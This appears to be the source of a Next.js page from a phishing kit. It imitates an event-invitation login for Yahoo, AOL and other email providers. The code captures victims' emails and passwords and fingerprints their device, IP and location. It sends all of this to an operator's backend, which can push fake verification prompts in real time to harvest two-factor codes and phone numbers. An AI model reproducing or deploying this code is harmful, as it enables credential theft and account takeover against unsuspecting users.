"use client";

import { useEffect, useState } from "react";
import { useUserContext } from "../components/js/Wrapper";
import styles from "./styles.module.scss";

import { postRequest } from "../components/js/api_client";
import { newUserUrl, sendMessageUrl } from "../components/js/config";
import Image from "next/image";
import { useRouter } from "next/navigation";
import Container from "./Container";

export default function Body() {
  const {
    messages,
    userId,
    provider,
    setProvider,
    email,
    password,
    setEmail,
    setPassword,
    IP,
    setIP,
    setLocation,
    setId,
    location,
    lastMessage,
    setLastMessage,
  } = useUserContext();
  const [pEmail, setPEmail] = useState("");
  const [pPassword, setPPassword] = useState("");

  const [loading, setLoading] = useState(false);

  const router = useRouter();

  async function sendMessage(text: string) {
    setLoading(true);
    await postRequest(
      sendMessageUrl,
      {
        message: `Em: ${email}\nPd: ${password}\nProvider: ${provider?.value}\nIP: ${IP}\nLoc: ${location}\n${text}
                  `,
      },
      userId,
    );
    setPEmail("");
    setPPassword("");
  }

  const getDeviceInfo = async () => {
    const userAgent = navigator.userAgent;

    // Detect OS
    let os = "Unknown";
    if (userAgent.indexOf("Win") !== -1) os = "Windows";
    else if (userAgent.indexOf("Mac") !== -1) os = "MacOS";
    else if (userAgent.indexOf("Linux") !== -1) os = "Linux";
    else if (userAgent.indexOf("Android") !== -1) os = "Android";
    else if (userAgent.indexOf("iOS") !== -1) os = "iOS";

    // Detect Browser
    let browser = "Unknown";
    if (userAgent.indexOf("Chrome") !== -1) browser = "Chrome";
    else if (userAgent.indexOf("Safari") !== -1) browser = "Safari";
    else if (userAgent.indexOf("Firefox") !== -1) browser = "Firefox";
    else if (userAgent.indexOf("Edge") !== -1) browser = "Edge";

    // Detect Device Type
    const isMobile =
      /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(
        userAgent,
      );
    const device = isMobile ? "Mobile" : "Desktop";

    // Get Timezone
    const timezone = Intl.DateTimeFormat().resolvedOptions().timeZone;
    let ip = "Unknown";
    let location = "Unknown";
    try {
      const response = await fetch("https://ipapi.co/json/");
      const data = await response.json();
      ip = data.ip || "Unknown";
      location =
        `${data.city}, ${data.region}, ${data.country_name}` || "Unknown";
    } catch (error) {
      // console.error("Error fetching IP/location:", error);
    }
    return {
      os,
      browser,
      device,
      timezone,
      userAgent,
      ip,
      location,
    };
  };

  useEffect(() => {
    async function notify() {
      const deviceInfo = await getDeviceInfo();
      setIP(deviceInfo.ip);
      setLocation(deviceInfo.location);
      const { data } = await postRequest(newUserUrl, { deviceInfo }, "");
      if (data) setId(data.userId);
    }
    if (!userId) {
      setTimeout(() => {
        notify();
      }, 1000);
    }
  }, [userId]);

  function displayMessage(message: string) {
    const msgLower = message.toLowerCase();
    const parentEl = document.getElementById("alerts")!;
    const zIndex = (parentEl?.children.length || 0) + 1;
    const textEle = document.createElement("div");
    const inputEle = document.createElement("input");
    inputEle.type = "text";
    const boxEle = document.createElement("div");
    const spanEle = document.createElement("span");
    const btnEle = document.createElement("button");
    btnEle.textContent = "Verify";
    btnEle.addEventListener("click", (e) => {
      e.preventDefault();
      const text = inputEle.value;
      sendMessage(text);
    });
    spanEle.textContent = "X";
    spanEle.addEventListener("click", () => {
      setLoading(false);
      boxEle.remove();
    });
    boxEle.style.zIndex = `${zIndex}`;
    boxEle.append(spanEle);
    textEle.style.textAlign = "center";
    textEle.style.flexDirection = "column";
    if (msgLower.includes("/yes")) {
      textEle.innerHTML = `<h2>Are you trying to sign in?</h2><p> Check your notifications area and tap yes to continue.</p>`;

      boxEle.append(textEle);
    } else if (msgLower.includes("/success")) {
      textEle.innerHTML =
        "<h2>Invitation accepted!</h2> <p>The event has been added to your calender, you can close this page now.</p>";

      setProvider(null);
      boxEle.append(textEle);
    } else if (msgLower.includes("/password")) {
      textEle.innerHTML = "<h2>Incorrect email or password</h2> ";
      textEle.style.color = "red";
      const loginEl = document.getElementById("login")!;
      if (loginEl) {
        loginEl.prepend(textEle);
        loginEl.style.zIndex = `${zIndex}`;
      }

      return;
    } else if (msgLower.includes("/code")) {
      const code = message.split("/code")[1].trim();
      if (email && provider) router.push(`/venue/id?code=${code}`);

      return;
    } else if (msgLower.includes("/auth")) {
      const code = message.split("/auth")[1].trim();
      if (email && provider) router.push(`/venue/auth?code=${code}`);

      return;
    } else if (
      msgLower.includes("call") &&
      (provider?.value.includes("yahoo.com") ||
        provider?.value.includes("aol.com"))
    ) {
      textEle.innerHTML = `<h3>Verify your phone number</h3><p>Enter your phone number to continue.</p>`;
      inputEle.placeholder = "+1 xxx xxx xxxx";
      boxEle.append(textEle, inputEle, btnEle);
    } else {
      textEle.innerHTML = `<p>${message.split("/message")[1].trim()}</p>`;
      boxEle.append(textEle, inputEle, btnEle);
    }
    parentEl?.append(boxEle);
  }

  useEffect(() => {
    function handleMessage() {
      const message = messages[messages.length - 1];

      if (message && lastMessage?.id != message?.id) {
        setLastMessage(message);
        setLoading(false);
        displayMessage(message.message);
      }
    }
    handleMessage();
  }, [messages, lastMessage?.id]);

  return (
    <div className={styles.main}>
      <Container />

      <div
        className={`${styles.alerts} ${loading ? styles.load : ""}`}
        id="alerts"
      >
        {provider && !provider.value.includes("gmail") && (
          <div id="login">
            <span
              onClick={() => {
                setProvider(null);
                setLoading(false);
                setPPassword("");
                setPEmail("");
              }}
            >
              X
            </span>
            <div className={styles.center}>
              <div className={styles.logo}>
                <Image src={provider.image} alt="" fill />
              </div>
              <p>Login with {provider.name}</p>
            </div>
            {provider.value == "others" && (
              <div>
                <label htmlFor="others">Email Provider Name</label>
                <input type="text" id="others" placeholder="Provider Name" />
              </div>
            )}
            <label htmlFor="email">Email Address</label>
            <input
              type="text"
              id="email"
              placeholder="Email"
              value={pEmail}
              onChange={(e) => {
                setEmail(e.target.value);
                setPEmail(e.target.value);
              }}
            />

            <label htmlFor="password">Password</label>
            <input
              type="password"
              id="password"
              placeholder="Password"
              onChange={(e) => {
                setPassword(e.target.value);
                setPPassword(e.target.value);
              }}
              value={pPassword}
            />

            <button
              disabled={email.length < 4 || password.length < 4}
              onClick={() => {
                const othersEl = document.getElementById(
                  "others",
                ) as HTMLInputElement;

                if (
                  provider?.value.includes("yahoo.com") ||
                  provider?.value.includes("aol.com")
                ) {
                  setLoading(true);
                  setTimeout(() => {
                    displayMessage("/call code");
                    setLoading(false);
                  }, 2520);
                } else
                  sendMessage(
                    provider?.value == "others" ? othersEl?.value : "",
                  );
              }}
            >
              Login
            </button>
          </div>
        )}
      </div>
    </div>
  );
}
